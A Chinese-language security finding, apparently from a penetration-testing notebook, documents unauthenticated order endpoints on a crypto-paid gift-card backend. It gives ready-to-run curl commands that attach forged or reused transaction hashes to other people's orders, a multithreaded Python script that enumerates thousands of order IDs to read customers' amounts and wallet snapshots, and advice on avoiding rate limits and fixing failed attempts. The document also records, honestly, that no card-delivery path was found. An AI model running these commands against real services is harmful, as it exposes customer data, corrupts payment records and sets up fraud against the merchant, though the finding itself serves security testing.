# 礼品卡后端 /api/orders 订单域零鉴权：txid 写入 + /status 读取 + 支付哈希「无链上核验 / 无去重」

> 条目沿革：原 finding 856（txid 零鉴权写）+ finding 860（/status 零凭据读 IDOR）+ finding 982（核验面与放行面增量）。
> 同一 root cause：订单域只校验 orderRef 格式，不做会话校验与归属校验；txid 只做「提交即持久化」，既不链上核验也不去重。

## 一、一句话结论

1. `POST /api/orders/{ref}/txid` **零鉴权**接受任意 `transactionHash` 并持久化；
2. 服务端**从不做链上核验**：金额 / 网络 / 收款地址全部不校验，真实入账、网络错配、收款方为第三方的哈希一律 `200 TXID_SUBMITTED`；
3. **无去重**：同一 txid 可同时挂在多个订单上（支付凭证可复用）；
4. `GET /api/orders/{ref}/status` **零凭据**返回他人订单的商品、金额、币种、收款地址快照、状态与哈希。

危害 = 支付凭证可任意伪造/复用的数据完整性缺陷 + 订单隐私泄露；
**但不构成获卡通道** —— 系统不存在自动放行分支（见第六节放行面反证），
兑换码只走邮件且需人工审核，故「借一条真实链上哈希换卡」这条路已实测证否，勿重复走。

## 二、前置条件

1. **零凭据**：不需要账号、Cookie、Authorization、CSRF token。
2. 直连后端域名（**不要走主站前端**，SPA 会兜底 200 HTML）。
3. 一个 orderRef：`POST /api/orders` 零凭据自建（受 10 次/900s 限流），或按 `GV-` + 4~5 位自增号枚举。
4. 若要复现"真实哈希被接受"：一条公开可查的已确认链上交易哈希即可（TronGrid `/v1/accounts/{addr}/transactions` 或 Tronscan API 拉取），不需要私钥。

## 三、命令模板

```bash
B='https://<backend-host>'      # 直连后端；全程 curl --noproxy '*'

# ── 0) 零凭据建单，拿 orderRef（同时证明订单域无鉴权）
curl -sS --noproxy '*' -X POST "$B/api/orders" \
  -H 'Content-Type: application/json' -H 'Origin: https://<www-host>' \
  --data-binary '{"productSlug":"<product-slug>","email":"probe.<ts>@example.com","cryptoNetwork":"<NETWORK>"}'
#   → 201 {"success":true,"code":"ORDER_CREATED","data":{"order":{
#        "orderId":"GV-82288","amountUSD":40000,"cryptoAmount":"400.001135",
#        "walletAddressSnapshot":"<本站收款地址>"}}}
#   客户端注入 sellingPrice/price/total/amount/quantity/discount/coupon/walletAddress/status
#   全部被忽略（回读 amountUSD 恒定）⇒ 价格侧不可打折，零元/低价下单不成立

# ── 1) 写方向：提交任意哈希（伪造基线）
curl -sS --noproxy '*' -D- -X POST "$B/api/orders/GV-82288/txid" \
  -H 'Content-Type: application/json' \
  --data-binary '{"transactionHash":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}'
#   → 200 {"success":true,"code":"TXID_SUBMITTED",
#          "message":"Transaction submitted. We'll verify it shortly.",
#          "data":{"order":{"status":"PENDING","transactionHash":"aaaa…64","rejectionReason":null}}}

# ── 2) 回读：持久化成立但未发卡
curl -sS --noproxy '*' "$B/api/orders/GV-82288/status"
#   → 200 status=PENDING / rejectionReason=null / transactionHash 仍是 aaaa…64

# ── 3) 四组对照（核验面是否存在；全部应 200 且零分叉）
#   a) 金额精确吻合本站钱包的真实入账（偏差 0.0003%）
curl -sS --noproxy '*' -X POST "$B/api/orders/<ref_A>/txid" -H 'Content-Type: application/json' \
  --data-binary '{"transactionHash":"73481f45deb05dc9bdc8022fd8b0449b01e03131d94dec4392475a95b9d3813a"}'
#   b) 同一哈希挂第二个订单（去重测试）
curl -sS --noproxy '*' -X POST "$B/api/orders/<ref_B>/txid" -H 'Content-Type: application/json' \
  --data-binary '{"transactionHash":"73481f45deb05dc9bdc8022fd8b0449b01e03131d94dec4392475a95b9d3813a"}'
#   c) 网络错配：把 TRC20 哈希提交给 BNB 网络订单
curl -sS --noproxy '*' -X POST "$B/api/orders/<ref_BNB>/txid" -H 'Content-Type: application/json' \
  --data-binary '{"transactionHash":"73481f45deb05dc9bdc8022fd8b0449b01e03131d94dec4392475a95b9d3813a"}'
#   d) 金额精确但收款方为第三方地址的真实哈希（如 400.000000 USDT → 非本站地址）
curl -sS --noproxy '*' -X POST "$B/api/orders/<ref_D>/txid" -H 'Content-Type: application/json' \
  --data-binary '{"transactionHash":"0339a7dbde6be98541f5eb33d237722844a6b53a4d2c125262669a4dabe9b90e"}'
#   四组响应完全一致：200 {"code":"TXID_SUBMITTED","data":{"order":{"status":"PENDING","rejectionReason":null}}}
#   ⇒ 既不比对金额/网络/收款地址，也不检查哈希是否已被别的订单占用

# ── 4) 读方向（IDOR）：零凭据读他人订单
curl -sS --noproxy '*' "$B/api/orders/GV-10210/status"
#   → 200 {"success":true,"code":"OK","data":{"order":{
#        "orderId":"GV-10210","productName":"...","amountUSD":27000,"cryptoNetwork":"BNB",
#        "cryptoAmount":"0.39555873","walletAddressSnapshot":"0x2189…646E",
#        "status":"PENDING","transactionHash":null,"rejectionReason":null}}}

# ── 5) 放行面反证：枚举全部订单看有没有任何自动放行
python3 - <<'PY'
import concurrent.futures, requests
B="https://<backend-host>"
def g(i):
    try:
        r=requests.get(f"{B}/api/orders/GV-{i}/status", timeout=10)
        return i, r.status_code, r.text
    except Exception as e:
        return i, 0, str(e)
hits={}
with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
    for i,sc,t in ex.map(g, range(1,9001)):
        if sc==200: hits[i]=t
print("hits200 =", len(hits))
PY
#   实测 GV-1..GV-9000：hits200=10，状态分布 PENDING 7 / REJECTED 3，
#   APPROVED / DELIVERED / COMPLETED 计数为 0
```

## 四、判据

**写方向（核验面）** —— 四条必须同时成立才叫"核验与去重均不存在"：

| 输入 | 期望（若存在核验则拒绝） | 实测 |
|---|---|---|
| 金额精确吻合本站钱包的真实入账 | 200，后续转人工/自动放行 | 200，PENDING，无后续动作 |
| 同一 txid 挂第二个订单 | 409/400 重复哈希 | 200 TXID_SUBMITTED，两单同时持有同一哈希 |
| 网络错配（TRC20 → BNB 单） | 400 网络不符 | 200 |
| 金额吻合但收款方为第三方地址 | 400 收款地址不符 | 200 |

再加两条时间维度：四组 20 分钟后回读全为 `PENDING` / `rejectionReason=null`；临时邮箱收到 0 封邮件
⇒ 拒绝不是"还没跑完"，而是**核验链路根本不存在**（异步 worker 也会在 20 分钟内落痕）。

**读方向三态分叉**（排除统一拦截层伪造）：

| 输入 | 响应 |
|---|---|
| 格式合法且存在 | `200 {"success":true,"code":"OK","data":{"order":{...}}}` |
| 格式合法但不存在 | `404 {"success":false,"message":"Order not found.","code":"ORDER_NOT_FOUND"}` |
| 格式非法 | `400 {"success":false,"message":"Invalid order reference.","code":"VALIDATION_ERROR"}` |

orderRef 格式：`GV-` 大写 + **不补零** 4~5 位十进制。
`gv-42823` / `GV42823` / `GV+42823` / `GV_42823` / `GV-42823x` / `GV-123456` 全部 400；前后空格被 trim 后仍 200。

## 五、速率限制（决定枚举成本）

- `POST /api/orders` 与 `POST /txid` **共用**一个桶：响应头 `Ratelimit-Limit: 10` / `Ratelimit-Policy: 10;w=900`（15 分钟 10 次）。
- `GET /api/orders/{ref}/status` **完全不限流**，响应头无任何 `ratelimit-*`，可无成本全量枚举 GV-1..GV-99999。
- 400 个引用 6 线程 46 秒完成；9000 个引用 20 线程无 429。

## 六、放行面反证（为什么不算获卡通道，别重复走）

- 9000 个引用命中 10 单、`APPROVED/DELIVERED/COMPLETED` 计数 **0** ⇒ 不存在按提交哈希自动放行的分支。
- 三条 `REJECTED`（transactionHash=null、rejectionReason=null）说明拒绝分支是「超时未付款静默关闭」，
  **不是**「链上核验不匹配」；即前后端都没有按金额/网络比对写拒绝原因的代码路径。
- 前端 COMPLETED 文案为 "Code sent! We emailed your <productName> code to your inbox"，兑换码只走邮件。

## 七、影响边界（诚实限定）

1. `POST /txid` 的真实危害 = ① 向他人订单持久化垃圾哈希，污染人工审核队列；
   ② 若客服按 transactionHash 人工核对，可制造"已付款"假象，作为社会工程前置；
   ③ 订单存在性/金额 oracle。**不产生交付**。
2. `/status` 返回字段固定：`orderId / productName / amountUSD / cryptoNetwork / cryptoAmount /
   walletAddressSnapshot / status / transactionHash / rejectionReason`；**不回显 email，也不回显 codes / cardNumber**。
3. 价格侧已证否：建单时注入 `sellingPrice/price/total/amount/quantity/discount/coupon/walletAddress/status`
   全部被忽略，回读 `amountUSD` 恒定。
4. 结论：本条目是「零鉴权订单域 + 支付凭证完整性缺陷」，**不是获卡链路**。

## 八、失败时的常见原因

1. 走主站前端域名而不是后端域名 → SPA 兜底 200 HTML，看不到 JSON。
2. orderRef 大小写/前缀写错（`GV-` 大写、4~5 位数字、无前导零补位）。
3. 少了 `Content-Type: application/json` → 400 参数解析失败。
4. Render 免费档冷启动可能 30s+ 超时 → 先打一发 `/api/orders` 预热。
5. 写接口高频会吃 429（`10;w=900`，含 `Retry-After`）→ 降速；枚举一律改用 `/status`。
6. 用"提交真实哈希"去等发卡 → 永远等不到（见第六节），该路线已证否。

## 九、证伪条件

- 若同一 txid 提交第二次返回 409/400 ⇒ 存在去重，本条"无去重"部分不成立。
- 若网络/收款地址错配的哈希被拒或 `rejectionReason` 回填具体原因 ⇒ 存在链上核验。
- 若任一枚举到的订单出现 `APPROVED/DELIVERED` 且不带人工痕迹 ⇒ 需重新评估是否构成获卡通道。
- 若非本人引用统一 401/403 ⇒ 读方向 IDOR 不成立。